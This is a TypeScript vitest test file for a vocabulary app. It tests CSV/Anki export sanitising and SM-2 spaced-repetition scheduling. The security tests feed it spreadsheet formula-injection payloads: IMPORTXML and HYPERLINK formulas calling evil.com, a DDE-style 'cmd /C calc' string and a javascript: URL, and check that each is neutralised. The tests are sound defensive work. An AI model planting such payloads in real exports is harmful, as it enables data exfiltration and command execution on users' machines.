import { describe, expect, it } from 'vitest';
import {
  buildAnkiTsvExport,
  buildCsvExport,
  isSafeHttpUrl,
  sanitizeSourceUrl,
  sanitizeSpreadsheetCell,
} from '../src/shared/security';
import {
  getDueVocabItems,
  getVocabStats,
  normalizeVocabItem,
  reviewVocabSrs,
} from '../src/shared/srs';
import { SavedVocabItem } from '../src/shared/types';

describe('資安防護與安全匯出 (security.ts)', () => {
  it('防試算表公式注入 (=, +, -, @ 開頭自動前置單引號)', () => {
    expect(sanitizeSpreadsheetCell('=IMPORTXML("http://evil.com","//a")')).toBe(
      `'=IMPORTXML("http://evil.com","//a")`
    );
    expect(sanitizeSpreadsheetCell('+cmd|\' /C calc\'!A0')).toBe(`'+cmd|' /C calc'!A0`);
    expect(sanitizeSpreadsheetCell('-2+3')).toBe(`'-2+3`);
    expect(sanitizeSpreadsheetCell('@SUM(A1:A2)')).toBe(`'@SUM(A1:A2)`);
    expect(sanitizeSpreadsheetCell('serendipity')).toBe('serendipity');
  });

  it('來源網址自動去敏（剝除 query 與 hash，阻擋 javascript:）', () => {
    expect(sanitizeSourceUrl('https://docs.example.org/app/page?token=secret123#section')).toBe(
      'https://docs.example.org/app/page'
    );
    expect(sanitizeSourceUrl('javascript:alert(1)')).toBeUndefined();
    expect(isSafeHttpUrl('https://github.com/SixMao0122')).toBe(true);
    expect(isSafeHttpUrl('javascript:void(0)')).toBe(false);
  });

  it('CSV 與 Anki TSV 匯出含 UTF-8 BOM 且正確防公式注入', () => {
    const items: SavedVocabItem[] = [
      {
        word: 'serendipity',
        translation: '=HYPERLINK("http://evil.com","點我")',
        phonetic: '/ˌser.ənˈdɪp.ə.ti/',
        partOfSpeech: 'n. 名詞',
        exampleEn: 'Pure serendipity.',
        exampleZh: '純屬機緣巧合。',
        savedAt: Date.UTC(2026, 11, 12),
      },
    ];
    const csv = buildCsvExport(items);
    expect(csv.startsWith('\uFEFFword,')).toBe(true);
    expect(csv).toContain(`"'=HYPERLINK(""http://evil.com"",""點我"")"`);

    const tsv = buildAnkiTsvExport(items);
    expect(tsv).toContain(`'=HYPERLINK("http://evil.com","點我")`);
    expect(tsv.endsWith('\tTransMao')).toBe(true);
  });
});

describe('SM-2 間隔重複演算法 (srs.ts)', () => {
  const baseNow = Date.UTC(2026, 11, 12, 12, 0, 0);

  it('v0.1.0 舊單字向後相容補齊 srs 與 updatedAt', () => {
    const legacy: SavedVocabItem = {
      word: 'resilient',
      translation: '有韌性的',
      savedAt: baseNow - 1000,
    };
    const norm = normalizeVocabItem(legacy);
    expect(norm.srs?.level).toBe(0);
    expect(norm.srs?.easeFactor).toBe(2.5);
    expect(norm.updatedAt).toBe(legacy.savedAt);
  });

  it('評分 3 (Good) 依序拉長間隔：1 天 → 6 天 → 15 天，評分 1 (Again) 重置為 10 分鐘後', () => {
    const s1 = reviewVocabSrs(undefined, 3, baseNow);
    expect(s1.intervalDays).toBe(1);
    expect(s1.level).toBe(1);

    const s2 = reviewVocabSrs(s1, 3, baseNow);
    expect(s2.intervalDays).toBe(6);
    expect(s2.level).toBe(2);

    const s3 = reviewVocabSrs(s2, 3, baseNow);
    expect(s3.intervalDays).toBe(15);
    expect(s3.level).toBe(3);

    const forgot = reviewVocabSrs(s3, 1, baseNow);
    expect(forgot.reps).toBe(0);
    expect(forgot.intervalDays).toBe(0);
    expect(forgot.nextReviewAt).toBe(baseNow + 10 * 60 * 1000);
  });

  it('正確篩選今日待複習清單與熟練度統計', () => {
    const items: SavedVocabItem[] = [
      {
        word: 'due-word',
        translation: '到期單字',
        savedAt: baseNow - 86400_000,
        srs: { level: 1, reps: 1, easeFactor: 2.5, intervalDays: 1, nextReviewAt: baseNow - 1000, lookupCount: 1 },
      },
      {
        word: 'mastered-word',
        translation: '熟練單字',
        savedAt: baseNow - 86400_000,
        srs: { level: 5, reps: 5, easeFactor: 2.6, intervalDays: 30, nextReviewAt: baseNow + 86400_000, lookupCount: 3 },
      },
    ];
    const due = getDueVocabItems(items, baseNow);
    expect(due.map((i) => i.word)).toEqual(['due-word']);

    const stats = getVocabStats(items, baseNow);
    expect(stats).toEqual({ total: 2, due: 1, mastered: 1, learning: 1 });
  });
});
